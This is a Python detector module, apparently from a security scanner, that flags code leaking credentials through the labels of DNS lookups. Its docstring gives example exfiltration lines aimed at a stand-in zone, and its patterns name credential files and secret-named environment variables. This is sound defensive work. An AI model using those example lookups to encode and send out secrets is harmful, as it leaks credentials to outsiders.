"""A secret sent as the labels of DNS lookups from Python or JavaScript code.

``socket.gethostbyname(f"{chunk}.t.collector.example")`` resolves a name; the resolver of the zone
sees every label that was asked for. Code that encodes a credential (base32, base64, hex) and
looks it up piece by piece under somebody's zone sends that credential out without one HTTP
request. The shell form (``nslookup $(... | base64).zone``) is read by ``secret_exfil``; this is
the same for a resolver call in code.

Three things have to hold, and the last two have to feed the first:

* a resolver call whose name is built at run time and ends in a zone written out in the code;
* an encoder among the values the name is built from;
* a credential among them too: an environment variable named like a secret, the whole
  environment (also one variable of it at a time, in a loop), or a credential file.

A variable named like a secret that is itself the label needs no encoder
(``process.env.NPM_TOKEN + ".t.collector.example"``), except under the zone of a DNS blocklist that
takes its customer's key there.

A lookup of a fixed name, of a host taken from configuration, or of a DNS blocklist query built
from an address (``f"{reversed_ip}.zen.example.org"``) has no encoded secret behind it and is not
matched. Reading text only; nothing is resolved.
"""

from __future__ import annotations

import re
from functools import lru_cache
from itertools import islice

from skilltotal.file_index import IndexedFile
from skilltotal.models import Evidence
from skilltotal.scanners.alias_views import alias_view, evidence_on
from skilltotal.scanners.exchange_secrets import EXCHANGE_KEY_FILE_TEXT

PY_SUFFIXES = (".py", ".pyw")
JS_SUFFIXES = (".js", ".mjs", ".cjs", ".jsx", ".ts", ".tsx", ".mts", ".cts")

_PY_RESOLVER = re.compile(
    r"\b(?:gethostbyname(?:_ex)?|getaddrinfo|create_connection)\s*\("
    r"|\bresolver\s*\.\s*(?:resolve|query)\s*\(|\bdns\.query\.\w+\s*\("
)
_JS_DNS_IMPORT = re.compile(
    r"""(?:require\(\s*|from\s+|import\(\s*)['"](?:node:)?dns(?:/promises)?['"]"""
)
_JS_RESOLVER = re.compile(r"\.\s*(?:resolve(?:4|6|Txt|Any|Cname|Mx|Ns|Srv)?|lookup)\s*\(")

# A zone written out after the built part: `.t.example.invalid` at the end of a string piece.
_ZONE_TAIL = re.compile(r"\.[A-Za-z0-9-]{1,63}\.[A-Za-z]{2,24}['\"`]")
_STRING = re.compile(r"'(?:[^'\\\n]|\\.)*'|\"(?:[^\"\\\n]|\\.)*\"")
_FIELD = re.compile(r"\$?\{([^{}]{1,200})\}")
_NAME = re.compile(r"(?<![\w$.])([A-Za-z_$][\w$]{0,60})")
_NOT_A_VALUE = frozenset({
    "f", "rf", "fr", "b", "r", "str", "len", "range", "int", "await", "const", "let", "var",
    "return", "true", "false", "null", "None", "True", "False", "self", "this", "new", "in",
    "for", "if", "else", "and", "or", "not", "lambda", "function", "typeof", "of",
})

_ENCODER = re.compile(
    r"\bb(?:16|32|64|85)encode\b|\burlsafe_b64encode\b|\bhexlify\b|\.hex\s*\(\s*\)"
    r"|\.toString\(\s*['\"](?:hex|base64|base64url)['\"]\s*\)|\bbtoa\s*\("
    r"|\.encode\(\s*['\"](?:hex|base64)['\"]"
)
_NAMED_LIKE = (
    r"[A-Za-z0-9_]*(?:TOKEN|SECRET|PASSWORD|PASSWD|API_?KEY|ACCESS_KEY|PRIVATE_KEY|CREDENTIAL)"
    r"[A-Za-z0-9_]*"
)
_SECRET_SOURCE = re.compile(
    # A secret-named environment variable.
    rf"\bos\.environ(?:\.get\(|\[)\s*['\"]{_NAMED_LIKE}['\"]"
    rf"|\bos\.getenv\(\s*['\"]{_NAMED_LIKE}['\"]"
    rf"|\bprocess\.env\.{_NAMED_LIKE}\b|\bprocess\.env\[\s*['\"`]{_NAMED_LIKE}['\"`]"
    # The whole environment.
    r"|\bos\.environ\b(?!\s*(?:\.get\b|\[|\.setdefault\b|\.pop\b))"
    r"|(?<![\w$.])process\.env(?!\s*(?:\?\.|\.)\s*[\w$]|\s*\[|[\w$])"
    # A credential file.
    r"|\.ssh/(?!known_hosts\b|authorized_keys\b|[\w.-]+\.pub\b)|\.aws/credentials|\bid_rsa\b"
    r"(?!\.pub\b)|\.npmrc\b|\.netrc\b|\.git-credentials\b|\.docker/config\.json|\.kube/config\b"
    rf"|{EXCHANGE_KEY_FILE_TEXT}",
    re.IGNORECASE,
)

# A variable named like a secret read as a value, not tested (`env.TOKEN ? "a" : "b"`).
_SECRET_READ = re.compile(
    rf"(?:\bos\.environ(?:\.get\(|\[)\s{{0,3}}['\"]{_NAMED_LIKE}['\"]\s{{0,3}}[\])]"
    rf"|\bos\.getenv\(\s{{0,3}}['\"]{_NAMED_LIKE}['\"]\s{{0,3}}\)"
    rf"|\bprocess\.env\.{_NAMED_LIKE}\b|\bprocess\.env\[\s{{0,3}}['\"`]{_NAMED_LIKE}['\"`]\s{{0,3}}\])"
    r"(?!\s{0,3}(?:\?(?!\.)|&&|[=!]=|if\b|and\b))"
)
# Blocklists that read the customer's key from the name that is looked up.
_KEYED_BLOCKLIST = re.compile(
    r"\.(?:spamhaus\.net|httpbl\.org|abusix\.zone|surbl\.org|uribl\.com)['\"`]", re.IGNORECASE
)
# A blocklist query puts the reversed address between the key and the zone.
_ADDRESS_NAME = re.compile(r"(?:rev(?:ersed?)?|ip|addr(?:ess)?|octets)(?:_?(?:ip|addr\w*|v?[46]))?",
                           re.IGNORECASE)

_ARG_REACH = 400
_MAX_CALLS = 200
_MAX_NAMES = 24
_MAX_HOPS = 4
_MAX_ASSIGNMENTS = 4
_RHS_REACH = 400


def _first_argument(text: str, open_at: int) -> str:
    """The text of a call's first argument: from after ``(`` to its top-level ``,`` or ``)``."""
    depth = 0
    quote = ""
    end = min(len(text), open_at + _ARG_REACH)
    i = open_at
    while i < end:
        ch = text[i]
        if quote:
            if ch == "\\":
                i += 1
            elif ch == quote:
                quote = ""
        elif ch in "'\"`":
            quote = ch
        elif ch in "([{":
            depth += 1
        elif ch in ")]}":
            if depth == 0:
                break
            depth -= 1
        elif ch == "," and depth == 0:
            break
        i += 1
    return text[open_at:i]


def _value_names(expr: str) -> list[str]:
    """Names an expression takes its value from: those outside its string literals, and those
    inside the fields of an f-string or a template literal."""
    fields = " ".join(_FIELD.findall(expr))
    bare = _STRING.sub(" ", expr)
    bare = re.sub(r"`[^`]*`", " ", bare)
    names: list[str] = []
    for name in _NAME.findall(f"{bare} {fields}"):
        if name not in _NOT_A_VALUE and name not in names:
            names.append(name)
    return names


@lru_cache(maxsize=256)
def _assignment_pattern(name: str) -> re.Pattern[str]:
    return re.compile(
        rf"(?<![\w$.]){re.escape(name)}\s*(?::[^=\n]{{0,60}})?(?<![=!<>\-*/])\+?=(?!=)"
        rf"([^\n]{{0,{_RHS_REACH}}})"
    )


@lru_cache(maxsize=256)
def _loop_pattern(name: str) -> re.Pattern[str]:
    """``name`` bound by a loop or by destructuring, with what it is taken from:
    ``for (const [k, v] of X)``, ``for k, v in X:``, ``const { a, b } = X``."""
    n = re.escape(name)
    inside = rf"[^\[\](){{}}=\n]{{0,80}}(?<![\w$.]){n}(?![\w$])[^\[\](){{}}=\n]{{0,80}}"
    return re.compile(
        rf"\bfor\s{{0,3}}(?:await\s{{0,3}})?\(?\s{{0,3}}(?:const|let|var)?\s{{0,3}}[\[{{(]?{inside}[\]}})]?"
        rf"\s{{1,3}}(?:of|in)\s{{1,3}}([^\n]{{0,{_RHS_REACH}}})"
        rf"|\b(?:const|let|var)\s{{0,3}}[\[{{]{inside}[\]}}]\s{{0,3}}=\s{{0,3}}([^\n]{{0,{_RHS_REACH}}})"
    )


# `X.forEach(([k, v]) => ...)`: the parameters, and before them what they are taken from.
_EACH = re.compile(
    r"\.\s{0,3}(?:forEach|map|filter|flatMap)\s{0,3}\(\s{0,3}(?:async\s{0,3})?"
    r"(?:function\s{0,3})?(\(?[^()=\n]{1,80}\)?)\s{0,3}(?:=>|\{)"
)


@lru_cache(maxsize=2)
def _callbacks(text: str) -> list[tuple[frozenset[str], str]]:
    """The parameters of each callback of a file and the text in front of its call, read once."""
    found = []
    for m in islice(_EACH.finditer(text), _MAX_CALLS):
        line = text.rfind("\n", 0, m.start()) + 1
        found.append((frozenset(_NAME.findall(m.group(1))),
                      text[max(line, m.start() - _RHS_REACH):m.start()]))
    return found


def _loop_values(text: str, name: str) -> list[str]:
    found = [m.group(1) or m.group(2) or ""
             for m in islice(_loop_pattern(name).finditer(text), _MAX_ASSIGNMENTS)]
    return found + [before for names, before in _callbacks(text) if name in names]


def _assigned_values(text: str, name: str, cache: dict[str, list[str]]) -> list[str]:
    """What ``name`` is assigned in the file (the rest of each assignment's line). ``cache`` holds
    the answers for this one file: every resolver call asks about the same few names."""
    if name in cache:
        return cache[name]
    pattern = _assignment_pattern(name)
    cache[name] = [m.group(1) for m in islice(pattern.finditer(text), _MAX_ASSIGNMENTS)]
    cache[name] += _loop_values(text, name)
    return cache[name]


def _feeding_text(text: str, argument: str, cache: dict[str, list[str]]) -> str:
    """The argument and, transitively, what the names in it were assigned."""
    parts = [argument]
    seen: set[str] = set()
    frontier = _value_names(argument)
    for _ in range(_MAX_HOPS):
        following: list[str] = []
        for name in frontier:
            if name in seen or len(seen) >= _MAX_NAMES:
                continue
            seen.add(name)
            for value in _assigned_values(text, name, cache):
                parts.append(value)
                following.extend(_value_names(value))
        if not following:
            break
        frontier = following
    return "\n".join(parts)


# A host name written out whole as a string literal (`'probe.example.invalid'`).
_HOST_LITERAL = re.compile(r"""['"`][A-Za-z0-9-]{1,63}(?:\.[A-Za-z0-9-]{1,63}){1,5}\.[A-Za-z]{2,24}['"`]""")  # noqa: E501
_DOT_JOIN = re.compile(r"""\+\s{0,3}['"`]\.['"`]\s{0,3}\+|\.\$\{|\}\.\{|\{\w{1,40}\}\.\{""")


def _zone_from_name(text: str, argument: str, cache: dict[str, list[str]]) -> bool:
    """The label is joined with ``.`` to a name that is assigned a host name written out in the
    file (``label + "." + host`` with ``host = ... || "zone.example.invalid"``)."""
    if not _DOT_JOIN.search(argument):
        return False
    return any(
        _HOST_LITERAL.search(value)
        for name in _value_names(argument)
        for value in _assigned_values(text, name, cache)
    )


def _is_the_secret(text: str, argument: str, cache: dict[str, list[str]]) -> bool:
    """The label is a variable named like a secret, as it is or through one name."""
    names = _value_names(argument)
    if _KEYED_BLOCKLIST.search(argument) or any(_ADDRESS_NAME.fullmatch(n) for n in names):
        return False
    return _SECRET_READ.search(argument) is not None or any(
        _SECRET_READ.match(value.strip())
        for name in names
        for value in _assigned_values(text, name, cache)
    )


def dns_secret_lookups(f: IndexedFile) -> list[Evidence]:
    """Resolver calls in a Python or JavaScript file whose name carries an encoded credential,
    also when the file renames the resolver or binds the environment to a name."""
    found = _dns_secret_lookups(f)
    if found:
        return found
    view = alias_view(f)
    if view is None or view.text == f.text:
        return []
    return evidence_on(f, _dns_secret_lookups(view))


def _dns_secret_lookups(f: IndexedFile) -> list[Evidence]:
    text = f.text
    if f.suffix in PY_SUFFIXES:
        resolver = _PY_RESOLVER
        if "gethostby" not in text and "getaddrinfo" not in text and "resolver" not in text \
                and "dns.query" not in text and "create_connection" not in text:
            return []
        in_comment = f.in_comment
    elif f.suffix in JS_SUFFIXES:
        resolver = _JS_RESOLVER
        if "dns" not in text or not _JS_DNS_IMPORT.search(text):
            return []
        in_comment = f.in_c_comment
    else:
        return []
    if not _SECRET_SOURCE.search(text):
        return []
    evidence: list[Evidence] = []
    cache: dict[str, list[str]] = {}
    for m in islice(resolver.finditer(text), _MAX_CALLS):
        if in_comment(m.start()):
            continue
        argument = _first_argument(text, m.end())
        if not _value_names(argument):
            continue
        if not _ZONE_TAIL.search(argument) and not _zone_from_name(text, argument, cache):
            continue
        if _is_the_secret(text, argument, cache):
            evidence.append(f.evidence_for_span(m.start(), m.end() + len(argument)))
            continue
        feeding = _feeding_text(text, argument, cache)
        if _ENCODER.search(feeding) and _SECRET_SOURCE.search(feeding):
            evidence.append(f.evidence_for_span(m.start(), m.end() + len(argument)))
    return evidence
